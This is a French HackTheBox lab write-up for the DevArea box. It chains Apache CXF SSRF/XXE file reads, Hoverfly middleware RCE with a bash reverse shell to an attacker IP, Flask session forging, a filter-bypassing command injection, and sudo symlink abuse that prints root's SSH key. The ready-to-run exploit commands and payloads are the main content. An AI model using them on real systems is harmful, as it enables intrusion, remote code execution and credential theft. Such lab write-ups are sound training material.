---
title: "DevArea — HackTheBox Writeup"
date: 2026-03-29
description: "Writeup de la box DevArea (Medium/Linux) sur HackTheBox : CVE-2022-46364 (CXF SSRF/XXE) + CVE-2025-54123 (Hoverfly RCE) + Flask session forging + sudo wildcard injection."
tags: ["HackTheBox", "HTB", "Medium", "Linux", "FTP Anonymous", "Apache CXF", "CVE-2022-46364", "Hoverfly", "CVE-2025-54123", "Flask", "Session Forging", "Sudo", "Privilege Escalation"]
---
 
## Introduction
 
DevArea est une box Linux de difficulté Medium sur HackTheBox. Elle expose un FTP en accès anonyme, un web service Java basé sur Apache CXF et deux instances Hoverfly (proxy / dashboard d'administration). L'exploitation initiale s'appuie sur la **CVE-2022-46364** (SSRF/XXE via MTOM dans CXF) pour exfiltrer des fichiers du serveur, puis sur la **CVE-2025-54123** (RCE authentifiée dans Hoverfly via le mécanisme de middleware) pour obtenir un shell. L'élévation de privilèges enchaîne la rétro-ingénierie d'une application Flask interne (`syswatch`), le forging d'un cookie de session signé, et l'injection dans un script sudoers mal échappé pour exfiltrer la clé SSH privée de `root`.
 
---
 
## Reconnaissance
 
### Scan Nmap
 
    nmap -sC -sV -A -T5 10.129.10.135
 
    PORT     STATE SERVICE VERSION
    21/tcp   open  ftp     vsftpd 3.0.5
    | ftp-anon: Anonymous FTP login allowed (FTP code 230)
    |_drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 pub
    22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
    80/tcp   open  http    Apache httpd 2.4.58
    |_http-title: Did not follow redirect to http://devarea.htb/
    8080/tcp open  http    Jetty 9.4.27.v20200227
    8500/tcp open  fmtp?
    |_      This is a proxy server. Does not respond to non-proxy requests.
    8888/tcp open  http    Golang net/http server
    |_http-title: Hoverfly Dashboard
    Service Info: OSs: Unix, Linux
 
On identifie cinq services exploitables :
 
- **FTP** (21) avec accès anonyme autorisé
- **HTTP** (80) qui redirige vers `devarea.htb`
- **Jetty** (8080) : serveur d'application Java
- **Port 8500** : proxy HTTP qui se présente explicitement comme tel
- **Hoverfly Dashboard** (8888) : interface d'administration de l'outil de mock/proxy [Hoverfly](https://hoverfly.io/)
On ajoute le domaine au fichier `/etc/hosts` :
 
    echo "10.129.10.135 devarea.htb" | sudo tee -a /etc/hosts
 
### Énumération web
 
Fuzzing des répertoires sur le vhost principal :
 
    ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
      -u http://devarea.htb/FUZZ -fw 1 -t 200
 
    assets                  [Status: 301]
    index                   [Status: 200]
    index.html              [Status: 200]
    server-status           [Status: 403]
 
Rien d'exploitable au niveau du serveur Apache. L'intérêt se porte sur les services tiers (Jetty/CXF et Hoverfly).
 
### FTP anonyme
 
On se connecte au FTP en anonyme et on récupère le contenu du répertoire `pub`. On y trouve un fichier `employee-service.jar` qui correspond manifestement à l'application Java exposée sur le port 8080.
 
---
 
## Foothold
 
### Analyse de l'application Java
 
On décompile l'archive Java avec [Bytecode Viewer](https://github.com/Konloch/bytecode-viewer) :
 
    wget https://github.com/Konloch/bytecode-viewer/releases/download/v2.12/Bytecode-Viewer-2.12.jar \
      -O BytecodeViewer.jar
 
![Décompilation de employee-service.jar](/images/devarea-bytecode-viewer.png)
 
L'analyse du `pom.xml` embarqué confirme l'utilisation d'**Apache CXF** dans une version vulnérable :
 
    <properties>
        <cxf.version>3.2.14</cxf.version>
    </properties>
 
L'application expose un endpoint SOAP `/employeeservice` qui reçoit des requêtes contenant un champ `content`. Toutes les versions d'Apache CXF antérieures à 3.5.5 / 3.4.10 sont vulnérables à la **CVE-2022-46364**.
 
### CVE-2022-46364 : SSRF/XXE via MTOM
 
La CVE-2022-46364 affecte la gestion par CXF des messages SOAP utilisant **MTOM/XOP** (Message Transmission Optimization Mechanism). Lorsqu'un message contient un élément `<xop:Include href="...">`, CXF résout l'URI fournie côté serveur sans validation suffisante. L'attaquant peut ainsi pointer vers `file://`, `http://` ou des URIs internes pour réaliser une SSRF ou lire des fichiers locaux.
 
> 💡 MTOM est un mécanisme d'optimisation pour transporter des données binaires dans les messages SOAP. XOP (XML-binary Optimized Packaging) permet de remplacer une portion de XML par une référence externe via `<xop:Include href="...">`. C'est cette résolution non sécurisée qui ouvre la SSRF/XXE.
 
PoC pour lire `/etc/passwd` :
 
    curl -s -X POST http://devarea.htb:8080/employeeservice \
      -H 'Content-Type: multipart/related; type="application/xop+xml"; start="<rootpart@example.com>"; boundary="MIMEBoundary"' \
      -d '--MIMEBoundary
    Content-Type: application/xop+xml; charset=UTF-8; type="text/xml"
    Content-Transfer-Encoding: 8bit
    Content-ID: <rootpart@example.com>
 
    <?xml version="1.0"?>
    <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                      xmlns:tns="http://devarea.htb/">
      <soapenv:Body>
        <tns:submitReport>
          <arg0>
            <confidential>false</confidential>
            <content><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///etc/passwd"/></content>
            <department>IT</department>
            <employeeName>test</employeeName>
          </arg0>
        </tns:submitReport>
      </soapenv:Body>
    </soapenv:Envelope>
    --MIMEBoundary--'
 
Le serveur retourne le contenu du fichier en base64. Après décodage, on identifie un utilisateur applicatif intéressant :
 
    dev_ryan:x:1001:1001::/home/dev_ryan:/bin/bash
 
### Énumération approfondie via la SSRF
 
On capitalise sur la primitive de lecture pour cartographier les services et trouver des credentials. Un script bash permet de boucler la lecture sur plusieurs chemins d'intérêt :
 
    for path in \
      "/proc/1/cmdline" \
      "/proc/self/cmdline" \
      "/proc/self/environ" \
      "/etc/systemd/system/hoverfly.service"; do
      result=$(curl -s -X POST http://devarea.htb:8080/employeeservice \
        -H 'Content-Type: multipart/related; type="application/xop+xml"; start="<rootpart@example.com>"; boundary="MIMEBoundary"' \
        -d "--MIMEBoundary
    Content-Type: application/xop+xml; charset=UTF-8; type=\"text/xml\"
    Content-Transfer-Encoding: 8bit
    Content-ID: <rootpart@example.com>
 
    <?xml version=\"1.0\"?>
    <soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\"
                      xmlns:tns=\"http://devarea.htb/\">
      <soapenv:Body>
        <tns:submitReport>
          <arg0>
            <confidential>false</confidential>
            <content><xop:Include xmlns:xop=\"http://www.w3.org/2004/08/xop/include\" href=\"file://$path\"/></content>
            <department>IT</department>
            <employeeName>test</employeeName>
          </arg0>
        </tns:submitReport>
      </soapenv:Body>
    </soapenv:Envelope>
    --MIMEBoundary--" | grep -oP '(?<=Content: ).*(?=</return>)')
      if [ -n "$result" ]; then
        echo "=== $path ==="
        echo "$result" | base64 -d 2>/dev/null | tr '\0' ' '
      fi
    done
 
Le fichier d'unité systemd de Hoverfly révèle les credentials utilisés au démarrage du service :
 
    === /etc/systemd/system/hoverfly.service ===
    [Service]
    User=dev_ryan
    Group=dev_ryan
    WorkingDirectory=/opt/HoverFly
    ExecStart=/opt/HoverFly/hoverfly -add -username admin -password O7IJ27MyyXiU -listen-on-host 0.0.0.0
 
On obtient le couple `admin:O7IJ27MyyXiU` pour le dashboard Hoverfly.
 
![Connexion au dashboard Hoverfly](/images/devarea-hoverfly-dashboard.png)
 
### CVE-2025-54123 : Hoverfly Middleware RCE
 
Hoverfly permet de définir un *middleware*, un programme exécuté par le proxy pour transformer les requêtes/réponses. L'API admin accepte un binaire et un script à exécuter. La [CVE-2025-54123](https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-r4h8-hfp2-ggmf) repose sur l'absence de restriction du binaire utilisable : un attaquant authentifié peut spécifier `/bin/bash` et fournir un script arbitraire, transformant la fonctionnalité légitime en RCE pure.
 
On récupère un token JWT via l'API d'authentification :
 
    TOKEN=$(curl -s -X POST http://devarea.htb:8888/api/token-auth \
      -H "Content-Type: application/json" \
      -d '{"username":"admin","password":"O7IJ27MyyXiU"}' | grep -oP '(?<=token":")[^"]+')
 
Test de la primitive d'exécution avec `whoami` :
 
    curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
      -H "Content-Type: application/json" \
      -H "Authorization: Bearer $TOKEN" \
      -d '{"binary":"/bin/bash","script":"whoami"}'
 
    {"error":"...STDOUT:\ndev_ryan\n"}
 
L'exécution se fait bien sous l'identité `dev_ryan`. On déclenche un reverse shell :
 
    curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
      -H "Content-Type: application/json" \
      -H "Authorization: Bearer $TOKEN" \
      -d '{"binary":"/bin/bash","script":"bash -i >& /dev/tcp/10.10.15.69/4444 0>&1"}'
 
---
 
## User
 
On réceptionne le shell sur la machine attaquante en tant que `dev_ryan`.
 
🚩 **User flag obtenu.**
 
---
 
## Privilege Escalation
 
### Énumération du compte
 
On vérifie les permissions sudo de `dev_ryan` :
 
    sudo -l
 
    User dev_ryan may run the following commands on devarea:
        (root) NOPASSWD: /opt/syswatch/syswatch.sh, !/opt/syswatch/syswatch.sh
            web-stop, !/opt/syswatch/syswatch.sh web-restart
 
`dev_ryan` peut exécuter le script `/opt/syswatch/syswatch.sh` en tant que `root` sans mot de passe, à l'exception des sous-commandes `web-stop` et `web-restart` qui sont explicitement bloquées. Cette restriction sélective suggère que ces commandes contrôlent un service web local qui est précisément la cible à étudier.
 
### Cartographie des services internes
 
    ss -tlnpu
 
    tcp   LISTEN ... 127.0.0.1:7777      0.0.0.0:*
    tcp   LISTEN ... *:8080              ("java",pid=1452,fd=26)
    tcp   LISTEN ... *:8500              ("hoverfly",pid=1453,fd=5)
    tcp   LISTEN ... *:8888              ("hoverfly",pid=1453,fd=6)
 
Un service écoute uniquement sur **localhost:7777**. Il s'agit de la GUI web de `syswatch`, lancée par l'utilisateur `syswatch` :
 
    syswatch  1471  ... /opt/syswatch/venv/bin/python /opt/syswatch/syswatch_gui/app.py
 
### Analyse du service syswatch
 
On récupère l'archive complète du service depuis le home de `dev_ryan` (`syswatch.zip`) pour l'analyser à froid sur la machine attaquante.
 
La base SQLite locale contient un compte `admin` avec un hash scrypt :
 
    strings syswatch.db
 
    CREATE TABLE users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE NOT NULL, password_hash TEXT NOT NULL)
    admin    scrypt:32768:8:1$IyKfiteB3TNFK6Hv$a0fbf5283db6a13859776827133e99d4d5ab43e85bedd05b06119e6fdca096ac81570d4497a836d09a155884182b6442cfcf6986b96310b514f34d9da871cb70
 
Plutôt que de tenter un cracking offline du hash scrypt (coûteux), on examine la configuration de l'application dans `/etc/syswatch.env` :
 
    SYSWATCH_SECRET_KEY=f3ac48a6006a13a37ab8da0ab0f2a3200d8b3640431efe440788beaefa236725
    SYSWATCH_ADMIN_PASSWORD=SyswatchAdmin2026
    SYSWATCH_LOG_DIR=/opt/syswatch/logs
    SYSWATCH_DB_PATH=/opt/syswatch/syswatch_gui/syswatch.db
    SYSWATCH_PLUGIN_DIR=/opt/syswatch/plugins
    SYSWATCH_BACKUP_DIR=/opt/syswatch/backup
 
Deux éléments critiques sont exposés :
 
- `SYSWATCH_SECRET_KEY` : la clé secrète Flask utilisée pour signer les cookies de session
- `SYSWATCH_ADMIN_PASSWORD` : le mot de passe `admin` en clair
### Forging d'un cookie de session Flask
 
Plutôt que de s'authentifier via le formulaire (qui peut nécessiter une interaction supplémentaire), on forge directement un cookie de session signé avec la `SECRET_KEY` récupérée. Le payload `{"user_id": 1, "username": "admin"}` correspond à une session admin valide.
 
> 💡 Flask sérialise les sessions côté client dans un cookie signé (mais non chiffré par défaut) avec `itsdangerous`. Quiconque possède la `SECRET_KEY` peut forger une session arbitraire, c'est une fuite équivalente à un *master key compromise* pour l'application.
 
![Génération du cookie de session forgé](/images/devarea-flask-session-forge.png)
 
On obtient un cookie de session `admin` valide :
 
    session=eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIn0.aclSXQ.PNv9FHfXOMxGBks0iIllSYybKcE
 
### Command injection dans /service-status
 
L'analyse du code de l'application révèle un endpoint `/service-status` qui passe le paramètre `service` à un appel shell sans sanitization correcte. L'enchaînement avec une substitution de commande permet d'injecter des commandes arbitraires côté `syswatch`.
 
Le caractère `/` étant filtré, on contourne en utilisant `$(pwd|cut -c1)` qui retourne le premier caractère du répertoire courant, soit `/`. Cette substitution permet de reconstruire les chemins absolus tout en évitant le filtre.
 
On dépose un script qui crée des liens symboliques vers la clé SSH privée de `root` :
 
    cat > /tmp/r << 'EOF'
    #!/bin/bash
    exec 2>&1
    ls -la /root/.ssh/
    ln -sf /root/.ssh/id_ed25519 /opt/syswatch/logs/edkey
    ln -sf edkey /opt/syswatch/logs/reader4
    EOF
    chmod 777 /tmp/r
 
On déclenche l'exécution via l'injection dans `/service-status` avec le cookie forgé :
 
    curl -b "session=eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIn0.aclSXQ.PNv9FHfXOMxGBks0iIllSYybKcE" \
      http://127.0.0.1:7777/service-status -X POST \
      --data-urlencode 'service=a|bash $(pwd|cut -c1)tmp$(pwd|cut -c1)r'
 
### Lecture de la clé privée via le binaire sudoers
 
Le service `syswatch` tourne sous l'utilisateur `syswatch`, lequel a accès en écriture à `/opt/syswatch/logs/`. On a donc créé un lien symbolique `reader4` qui pointe vers la clé privée de `root`. Il ne reste qu'à utiliser le binaire autorisé par sudoers (`syswatch.sh`) pour lire ce fichier en tant que `root` :
 
    sudo /opt/syswatch/syswatch.sh logs reader4
 
    -----BEGIN OPENSSH PRIVATE KEY-----
    b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
    QyNTUxOQAAACAC5IeGvL9E5zPYZe7LhpHMcVRsSsUf9Tbhbt7fJqMKfwAAAJCpWMQqqVjE
    KgAAAAtzc2gtZWQyNTUxOQAAACAC5IeGvL9E5zPYZe7LhpHMcVRsSsUf9Tbhbt7fJqMKfw
    AAAEAgx+KGKmchYnjPrbBgHwaX9SV9+qcdc5p+kHrSVpwMMALkh4a8v0TnM9hl7suGkcxx
    VGxKxR/1NuFu3t8mowp/AAAADHJvb3RAZGV2YXJlYQE=
    -----END OPENSSH PRIVATE KEY-----
 
On sauvegarde la clé localement et on se connecte en SSH en tant que `root` :
 
    chmod 600 root_id_ed25519
    ssh -i root_id_ed25519 root@devarea.htb
 
🚩 **Root flag obtenu.**
 
---
 
## Conclusion
 
Cette box Medium illustre une chaîne d'attaque combinant deux CVE récentes et un enchaînement classique d'erreurs de configuration côté Linux :
 
1. **FTP anonyme + décompilation Java** : récupération du `.jar` du service exposé pour identifier la stack vulnérable
2. **CVE-2022-46364** : SSRF/XXE via MTOM dans Apache CXF pour exfiltrer la configuration systemd et récupérer les credentials Hoverfly
3. **CVE-2025-54123** : RCE authentifiée via le middleware Hoverfly pour obtenir un shell `dev_ryan`
4. **Forging Flask** : récupération de la `SECRET_KEY` dans `/etc/syswatch.env` pour signer un cookie admin valide
5. **Injection + symlink + sudoers** : exploitation d'une command injection dans le service local pour faire pointer un fichier de log vers la clé SSH de `root`, puis lecture via le binaire sudoers autorisé
Points clés à retenir :
 
- Un FTP anonyme exposant le binaire d'une application interne donne un accès gratuit à la décompilation et à l'identification des CVE applicables
- La CVE-2022-46364 transforme tout endpoint Apache CXF acceptant du XOP en primitive de lecture de fichiers, la version doit impérativement être à jour
- La fonctionnalité de middleware d'Hoverfly est par conception une exécution de code : un compte admin compromis équivaut à une RCE
- La `SECRET_KEY` Flask est un secret de niveau équivalent au mot de passe admin, son exposition dans un fichier d'environnement permet le forging arbitraire de sessions
- Les scripts sudoers qui acceptent un nom de fichier en argument doivent valider la cible (résolution de symlinks, vérification du propriétaire) sous peine de devenir une primitive de lecture/écriture en `root`